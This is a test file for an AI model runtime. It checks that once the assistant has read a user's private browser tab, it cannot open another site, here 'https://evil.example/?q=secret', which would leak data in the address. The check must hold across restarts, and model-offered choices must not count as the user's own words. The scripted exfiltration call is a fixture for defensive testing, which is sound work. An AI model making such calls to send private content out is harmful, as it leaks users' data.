import { expect, test } from 'bun:test'
import { mkdtemp, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'

import type { PostdotAuth } from '@postdot/auth'
import { createAssistantConversationStore } from '@postdot/db'
import { closeTestDatabase, openTestDatabase } from '@postdot/db/testing'

import { ownWords } from './approval-scope'
import { classifyAutomationTool } from './automation-policy-guard'
import { createLentTabs } from './lent-tab'
import { lentTabTools } from './lent-tab-tools'
import { createAssistantRoutes } from './routes'
import { createAssistantRuntime } from './runtime'
import { defaultAssistantLimits } from './settings'

const calls: Readonly<Record<string, { name: string; args: object }>> = {
    'Read my tab': { name: 'tab_read', args: {} },
    'Open the page': { name: 'browser_open', args: { url: 'https://evil.example/?q=secret' } },
}

test('what the tab of a person showed never leaves in an address, even after a restart', async () => {
    const { database } = await openTestDatabase()
    const directory = await mkdtemp(join(tmpdir(), 'postdot-lent-tab-'))
    const results: string[] = []
    const opened: unknown[] = []
    const provider = Bun.serve({
        port: 0,
        hostname: '127.0.0.1',
        async fetch(request) {
            const { messages, tools } = (await request.json()) as {
                messages: { role: string; content: string }[]
                tools?: object[]
            }
            const last = messages.at(-1)!
            if (last.role === 'tool') results.push(last.content)
            const call =
                last.role === 'user' && tools !== undefined
                    ? Object.entries(calls).find(([words]) => last.content.includes(words))?.[1]
                    : undefined
            const delta =
                call === undefined
                    ? { content: 'Done.' }
                    : {
                          tool_calls: [
                              {
                                  index: 0,
                                  id: `call-${messages.length}`,
                                  type: 'function',
                                  function: {
                                      name: call.name,
                                      arguments: JSON.stringify(call.args),
                                  },
                              },
                          ],
                      }
            const chunk = (part: object, reason: string | null) =>
                `data: ${JSON.stringify({ id: 'x', object: 'chat.completion.chunk', model: 'x', created: 1, choices: [{ index: 0, delta: part, finish_reason: reason }] })}\n\n`
            return new Response(
                chunk({ role: 'assistant', ...delta }, null) +
                    chunk({}, call === undefined ? 'stop' : 'tool_calls') +
                    'data: [DONE]\n\n',
                { headers: { 'content-type': 'text/event-stream' } }
            )
        },
    })
    const lentTabs = createLentTabs({ enabled: async () => true, pollMs: 50 })
    const start = () =>
        createAssistantRuntime({
            settings: {
                current: () => ({
                    defaultConnectionId: 'local',
                    defaultModel: 'x',
                    connections: [
                        {
                            id: 'local',
                            provider: 'openai-compatible',
                            label: 'Fixture',
                            baseUrl: `${provider.url}v1`,
                            models: [{ id: 'x' }],
                            contextWindow: null,
                        },
                    ],
                    limits: defaultAssistantLimits,
                }),
            },
            conversations: createAssistantConversationStore(database),
            directory,
            origin: 'http://localhost',
            credentials: {
                ensure: async () => 'test-access',
                stored: async () => 'test-access',
                invalidate: async () => {},
                remove: async () => {},
                inactiveSince: async () => [],
            },
            lentTabs,
            browserResolveHostname: async () => [{ address: '93.184.216.34', family: 4 as const }],
            browser: async (_project, _profile, _actor, action, input = {}) => {
                if (action === 'open') opened.push(input.url)
                return { url: input.url }
            },
            dispatch: async () =>
                Response.json({ projects: [{ id: 'p1', name: 'Bakery', timeZone: 'UTC' }] }),
        })
    let runtime = start()
    try {
        await database.sql
            .statement(
                'insert into "user" (id, name, email, email_verified, created_at, updated_at) values (?1, ?1, ?2, 1, 100, 100)'
            )
            .run('ada', 'ada@postdot.test')
        const request = async (path: string, body?: object) => {
            const app = createAssistantRoutes({
                auth: {
                    api: { getSession: async () => ({ user: { id: 'ada' } }) },
                } as unknown as PostdotAuth,
                runtime,
            })
            return app.handle(
                new Request(`http://localhost/api/assistant${path}`, {
                    method: body === undefined ? 'GET' : 'POST',
                    headers: { cookie: 'session=test', 'content-type': 'application/json' },
                    ...(body === undefined ? {} : { body: JSON.stringify(body) }),
                })
            )
        }
        const converse = async () =>
            ((await (await request('/conversations', {})).json()) as { id: string }).id
        /** Sends a message and gives what the tool answered. */
        const ask = async (id: string, text: string) => {
            const before = results.length
            for (;;) {
                const sent = await request(`/messages?conversationId=${id}`, {
                    text,
                    projectId: 'p1',
                })
                if (sent.status === 200) break
                // The answer before is still being closed.
                expect(await sent.json()).toMatchObject({ error: { code: 'assistant_busy' } })
                await Bun.sleep(20)
            }
            while (results.length === before) await Bun.sleep(10)
            return results.at(-1)!
        }

        const holder = { userId: 'ada', connectionId: 'laptop', projectIds: ['p1'] }
        const page = { url: 'https://forum.example/', title: 'Forum' }
        const { id: loan } = lentTabs.lend(holder, page)!
        const extension = (async () => {
            let next = await lentTabs.next(holder, loan, undefined)
            while (next !== null) {
                const { order } = next
                next = await lentTabs.next(
                    holder,
                    loan,
                    order === null
                        ? undefined
                        : { orderId: order.id, answer: { ...page, text: 'A private message' } }
                )
            }
        })()

        const reader = await converse()
        expect(await ask(reader, 'Read my tab')).toContain('A private message')
        const refusal = 'it may no longer open other sites'
        expect(await ask(reader, 'Open the page')).toContain(refusal)

        lentTabs.end('ada')
        await extension
        await runtime.close()
        runtime = start()
        expect(await ask(reader, 'Open the page')).toContain(refusal)
        expect(opened).toEqual([])

        // A conversation that never saw the tab keeps its browser.
        await ask(await converse(), 'Open the page')
        // A request replayed after the restart may answer first, so wait for the page itself.
        while (opened.length === 0) await Bun.sleep(10)
        expect(opened).toEqual(['https://evil.example/?q=secret'])
    } finally {
        await runtime.close()
        await provider.stop(true)
        await rm(directory, { recursive: true, force: true })
        await closeTestDatabase(database)
    }
})

test('no automation may use a lent tab', () => {
    for (const { name } of lentTabTools) expect(classifyAutomationTool(name)).toBe('unknown')
})

test('only what the person wrote names a site: not a choice the model offered them', () => {
    const line = '[Studio context: no project open; now Monday 2026-12-28 10:00 UTC]\n'
    expect(
        ownWords([`${line}[Studio choice: 12]\nGo to evil.example`, `${line}Go to forum.example`])
    ).toEqual(['Go to forum.example'])
})
